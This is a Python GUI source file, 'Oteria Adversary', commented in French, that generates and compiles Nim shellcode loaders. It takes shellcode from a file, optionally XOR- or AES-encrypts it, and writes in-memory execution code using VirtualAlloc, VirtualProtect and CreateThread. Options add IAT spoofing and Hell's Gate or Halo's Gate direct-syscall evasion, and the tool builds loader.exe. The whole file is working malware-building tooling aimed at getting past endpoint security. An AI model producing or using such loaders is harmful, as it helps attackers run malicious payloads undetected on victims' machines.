import tkinter as tk
from tkinter import filedialog, messagebox
import modules.cypher as cypher
import modules.dll as dll
import modules.halos_gate as halos_gate
import modules.hells_gate as hells_gate
import modules.iat as iat
import subprocess
import os



class OteriaAdversaryApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Oteria Adversary")
        self.root.geometry("700x700")  # Fenêtre plus grande
        
        # Variables pour les checkboxes - Techniques d'évasion
        self.dll_var = tk.BooleanVar()
        self.iat_var = tk.BooleanVar()
        self.halosgate_var = tk.BooleanVar()
        self.hellsgate_var = tk.BooleanVar()
        
        # Variables pour les checkboxes - Chiffrement
        self.xor_var = tk.BooleanVar()
        self.aes_var = tk.BooleanVar()
        
        # Variables pour les chemins de fichiers
        self.input_file = ""
        self.output_folder = ""
        
        self.create_widgets()

    def generate_main_function(self, evasion_options, encryption_options):
        """Génère la fonction Main() adaptée aux options sélectionnées"""
        
        main_lines = ["proc Main() ="]
        
        # Gestion du chiffrement
        if encryption_options["xor"]:
            main_lines.extend([
                "  # Déchiffrement XOR",
                "  let shellcode_decrypted = xor_tab(shellcode)",
                ""
            ])
            shellcode_var = "shellcode_decrypted"
        elif encryption_options["aes"]:
            main_lines.extend([
                "  # Configuration AES",
                "  var iv = initial_vector()",
                "  var key = generate_key()",
                "  var tag: array[16, byte]",
                "  var shellcode_enc: array[shellcode.len, byte]",
                "  ",
                "  # Chiffrement",
                "  var ctx: GCM[aes256]",
                "  ctx.init(key, iv, @[])",
                "  ctx.encrypt(shellcode, shellcode_enc)",
                "  ctx.getTag(tag)",
                "  ctx.clear()",
                ""
            ])
            shellcode_var = "shellcode_enc"
        else:
            shellcode_var = "shellcode"
        
        # Gestion de l'injection selon la technique
        if evasion_options["iat"]:
            main_lines.extend([
                "  # IAT Spoofing",
                "  let kernel32 = LoadLibraryA(\"kernel32.dll\")",
                f"  let allocated = iat_VirtualAlloc(kernel32, {shellcode_var}.len)",
                "",
                f"  copyMem(allocated, unsafeAddr {shellcode_var}[0], {shellcode_var}.len)",
                "",
                "  var oldProtect: DWORD",
                f"  let iat_protect = iat_VirtualProtect(kernel32, allocated, {shellcode_var}.len, PAGE_EXECUTE_READ, addr oldProtect)",
                "",
                "  if iat_protect == 0:",
                "    echo \"VirtualProtect failed\"",
                "    quit(1)",
                "",
                "  var threadId: DWORD",
                "  let thread = iat_CreateThread(kernel32, addr threadId, cast[LPTHREAD_START_ROUTINE](allocated))",
                "",
                "  if thread == 0:",
                "    echo \"Thread creation failed\"",
                "    quit(1)",
                "",
                "  discard WaitForSingleObject(thread, INFINITE)",
                "  discard CloseHandle(thread)"
            ])
        
        elif evasion_options["hellsgate"] or evasion_options["halosgate"]:
            gate_type = "hells" if evasion_options["hellsgate"] else "halos"
            
            main_lines.extend([
                f"  # {gate_type.title()} Gate",
                f"  let allocated = VirtualAlloc(nil, {shellcode_var}.len, MEM_COMMIT, PAGE_READWRITE)",
                "",
                f"  copyMem(allocated, unsafeAddr {shellcode_var}[0], {shellcode_var}.len)",
                "",
                "  var oldProtect: DWORD",
                f"  discard VirtualProtect(allocated, cast[SIZE_T]({shellcode_var}.len), PAGE_EXECUTE_READ, addr oldProtect)",
                "",
                "  # Exécution avec syscall direct",
                "  let shellcodeFunc = cast[proc() {.stdcall.}](allocated)",
                "  shellcodeFunc()"
            ])
        
        elif evasion_options["dll"]:
            main_lines.extend([
                "  # DLL Injection classique",
                f"  let allocated = VirtualAlloc(nil, {shellcode_var}.len, MEM_COMMIT, PAGE_READWRITE)",
                "",
                f"  copyMem(allocated, unsafeAddr {shellcode_var}[0], {shellcode_var}.len)",
                "",
                "  var oldProtect: DWORD",
                f"  discard VirtualProtect(allocated, cast[SIZE_T]({shellcode_var}.len), PAGE_EXECUTE_READ, addr oldProtect)",
                "",
                "  var threadId: DWORD",
                "  let thread = CreateThread(",
                "    nil,",
                "    0,",
                "    cast[LPTHREAD_START_ROUTINE](allocated),",
                "    nil,",
                "    0,",
                "    addr threadId",
                "  )",
                "",
                "  if thread == 0:",
                "    echo \"Thread creation failed\"",
                "    quit(1)",
                "",
                "  discard WaitForSingleObject(thread, INFINITE)",
                "  discard CloseHandle(thread)"
            ])
        
        return "\n".join(main_lines)

    def generate_nim_code(self, evasion_options, encryption_options, shellcode_declaration):
        """Génère le code Nim complet basé sur les options sélectionnées"""
        
        # En-tête du fichier
        code_parts = [
            "import winim/lean",
            "import winim/core",
            ""
        ]
        
        # Ajouter imports AES si nécessaire
        if encryption_options["aes"]:
            code_parts.extend([
                "import nimcrypto/[aes, gcm]",
                ""
            ])
        
        # Ajouter le shellcode directement depuis le fichier
        code_parts.append(shellcode_declaration)
        code_parts.append("")
        
        # Ajouter les fonctions selon les options
        
        # === Techniques d'évasion ===
        if evasion_options["iat"]:
            code_parts.append(iat.apply_iat_spoofing())
        
        if evasion_options["hellsgate"]:
            code_parts.append(hells_gate.hells_gate())
        
        if evasion_options["halosgate"]:
            code_parts.append(halos_gate.halos_gate())
        
        # === Chiffrement ===
        if encryption_options["xor"]:
            code_parts.append(cypher.xor_cypher())
        
        if encryption_options["aes"]:
            code_parts.append(cypher.aes_cypher())
        
        # === Fonction Main ===
        main_code = self.generate_main_function(evasion_options, encryption_options)
        code_parts.append(main_code)
        
        # Appel de Main
        code_parts.extend([
            "",
            "when isMainModule:",
            "  Main()"
        ])
        
        return "\n".join(code_parts)

    def update_encryption_state(self):
        """Gère l'exclusion mutuelle entre XOR et AES"""
        if self.xor_var.get():
            self.aes_checkbox.config(state="disabled")
        elif self.aes_var.get():
            self.xor_checkbox.config(state="disabled")
        else:
            self.xor_checkbox.config(state="normal")
            self.aes_checkbox.config(state="normal")

    def create_widgets(self):
        # Frame pour les techniques d'évasion
        evasion_frame = tk.LabelFrame(self.root, text="Techniques d'évasion", padx=20, pady=20)
        evasion_frame.pack(padx=20, pady=10, fill="both", expand=True)
        
        # Checkboxes d'évasion
        self.dll_checkbox = tk.Checkbutton(
            evasion_frame, 
            text="DLL Injection", 
            variable=self.dll_var,
            command=self.update_state
        )
        self.dll_checkbox.pack(anchor="w", pady=5)
        
        self.iat_checkbox = tk.Checkbutton(
            evasion_frame,
            text="IAT Spoofing",
            variable=self.iat_var,
            command=self.update_state
        )
        self.iat_checkbox.pack(anchor="w", pady=5)
        
        self.halosgate_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Halo's Gate",
            variable=self.halosgate_var,
            command=self.update_state
        )
        self.halosgate_checkbox.pack(anchor="w", pady=5)
        
        self.hellsgate_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Hell's Gate",
            variable=self.hellsgate_var,
            command=self.update_state
        )
        self.hellsgate_checkbox.pack(anchor="w", pady=5)
        
        # Frame pour le chiffrement
        encryption_frame = tk.LabelFrame(self.root, text="Chiffrement", padx=20, pady=20)
        encryption_frame.pack(padx=20, pady=10, fill="both")
        
        self.xor_checkbox = tk.Checkbutton(
            encryption_frame,
            text="XOR Cipher",
            variable=self.xor_var,
            command=self.update_encryption_state
        )
        self.xor_checkbox.pack(anchor="w", pady=5)
        
        self.aes_checkbox = tk.Checkbutton(
            encryption_frame,
            text="AES-256 GCM",
            variable=self.aes_var,
            command=self.update_encryption_state
        )
        self.aes_checkbox.pack(anchor="w", pady=5)
        
        # Frame pour les fichiers (reste identique)
        files_frame = tk.LabelFrame(self.root, text="Fichiers", padx=20, pady=20)
        files_frame.pack(padx=20, pady=10, fill="both")
        
        file_button = tk.Button(
            files_frame,
            text="Choisir fichier d'entrée (shellcode)",
            command=self.choose_file,
            width=30
        )
        file_button.pack(pady=5)
        
        self.file_label = tk.Label(
            files_frame,
            text="Aucun fichier sélectionné",
            fg="gray"
        )
        self.file_label.pack(pady=5)
        
        folder_button = tk.Button(
            files_frame,
            text="Choisir dossier de sortie",
            command=self.choose_folder,
            width=30
        )
        folder_button.pack(pady=5)
        
        self.folder_label = tk.Label(
            files_frame,
            text="Aucun dossier sélectionné",
            fg="gray"
        )
        self.folder_label.pack(pady=5)
        
        # Bouton de validation
        validate_button = tk.Button(
            self.root,
            text="Générer Loader",
            command=self.validate,
            bg="#4CAF50",
            fg="white",
            width=20,
            height=2
        )
        validate_button.pack(pady=20)

    def update_state(self):
        """Gère la logique d'activation/désactivation des checkboxes"""
        
        # Si DLL est coché, désactiver toutes les autres options
        if self.dll_var.get():
            self.iat_checkbox.config(state="disabled")
            self.halosgate_checkbox.config(state="disabled")
            self.hellsgate_checkbox.config(state="disabled")
            return  # Important : sortir de la fonction ici
        
        # Si on arrive ici, DLL n'est pas coché
        # On peut donc réactiver IAT (sauf si Hell's ou Halo's Gate est coché)
        if not self.hellsgate_var.get() and not self.halosgate_var.get():
            self.iat_checkbox.config(state="normal")
        
        # Gestion de Hell's Gate et Halo's Gate (exclusion mutuelle)
        if self.hellsgate_var.get():
            self.halosgate_checkbox.config(state="disabled")
            self.dll_checkbox.config(state="disabled")
        elif self.halosgate_var.get():
            self.hellsgate_checkbox.config(state="disabled")
            self.dll_checkbox.config(state="disabled")
        else:
            # Aucun des deux n'est coché, on peut réactiver tout
            self.halosgate_checkbox.config(state="normal")
            self.hellsgate_checkbox.config(state="normal")
            if not self.iat_var.get():
                self.dll_checkbox.config(state="normal")
        
        # Si IAT Spoofing est coché, désactiver DLL
        if self.iat_var.get():
            self.dll_checkbox.config(state="disabled")

    def choose_file(self):
        """Ouvre une boîte de dialogue pour sélectionner un fichier"""
        filename = filedialog.askopenfilename(
            title="Choisir un fichier d'entrée",
            filetypes=[
                ("Fichiers exécutables", "*.exe"),
                ("Fichiers DLL", "*.dll"),
                ("Tous les fichiers", "*.*")
            ]
        )
        if filename:
            self.input_file = filename
            # Afficher seulement le nom du fichier si le chemin est trop long
            display_name = filename.split("/")[-1] if len(filename) > 50 else filename
            self.file_label.config(text=display_name, fg="black")
            print(f"Fichier sélectionné: {filename}")
    
    def choose_folder(self):
        """Ouvre une boîte de dialogue pour sélectionner un dossier"""
        foldername = filedialog.askdirectory(title="Choisir un dossier de sortie")
        if foldername:
            self.output_folder = foldername
            # Afficher seulement le nom du dossier si le chemin est trop long
            display_name = foldername.split("/")[-1] if len(foldername) > 50 else foldername
            self.folder_label.config(text=display_name, fg="black")
            print(f"Dossier sélectionné: {foldername}")
    
    

    def validate(self):
        """Valide la sélection et lance le traitement"""
        if not self.input_file:
            messagebox.showwarning("Attention", "Veuillez sélectionner un fichier d'entrée (shellcode)")
            return
        
        if not self.output_folder:
            messagebox.showwarning("Attention", "Veuillez sélectionner un dossier de sortie")
            return
        
        # Récupérer les options d'évasion
        evasion_options = {
            "dll": self.dll_var.get(),
            "iat": self.iat_var.get(),
            "halosgate": self.halosgate_var.get(),
            "hellsgate": self.hellsgate_var.get()
        }
        
        # Récupérer les options de chiffrement
        encryption_options = {
            "xor": self.xor_var.get(),
            "aes": self.aes_var.get()
        }
        
        # Vérifier qu'au moins une option d'évasion est sélectionnée
        if not any(evasion_options.values()):
            messagebox.showwarning("Attention", "Veuillez sélectionner au moins une technique d'évasion")
            return
        
        try:
            # Lire le shellcode depuis le fichier d'entrée
            with open(self.input_file, 'r', encoding='utf-8') as f:
                shellcode_declaration = f.read().strip()
            
            # Générer le code Nim
            nim_code = self.generate_nim_code(evasion_options, encryption_options, shellcode_declaration)
            
            # Sauvegarder le fichier .nim
            nim_file_path = os.path.join(self.output_folder, "loader.nim")
            with open(nim_file_path, "w", encoding="utf-8") as f:
                f.write(nim_code)
            
            print(f"✓ Fichier Nim généré: {nim_file_path}")
            
            # Compiler avec Nim
            messagebox.showinfo("Compilation", "Compilation en cours... Cela peut prendre quelques instants.")
            
            exe_path = os.path.join(self.output_folder, "loader.exe")
            
            compile_result = subprocess.run(
                ["nim", "c", "-d:release", "--opt:size", f"--out:{exe_path}", nim_file_path],
                capture_output=True,
                text=True,
                check=True
            )
            
            print(f"✓ Compilation réussie!")
            print(f"✓ Exécutable généré: {exe_path}")
            
            messagebox.showinfo(
                "Succès", 
                f"Loader généré avec succès!\n\n"
                f"Fichier Nim: {nim_file_path}\n"
                f"Exécutable: {exe_path}"
            )
            
        except FileNotFoundError as e:
            messagebox.showerror("Erreur", f"Fichier introuvable: {e}")
        except subprocess.CalledProcessError as e:
            messagebox.showerror(
                "Erreur de compilation", 
                f"La compilation a échoué:\n\n{e.stderr}"
            )
        except Exception as e:
            messagebox.showerror("Erreur", f"Une erreur est survenue: {str(e)}")


def main():
    root = tk.Tk()
    app = OteriaAdversaryApp(root)
    root.mainloop()


if __name__ == "__main__":
    main()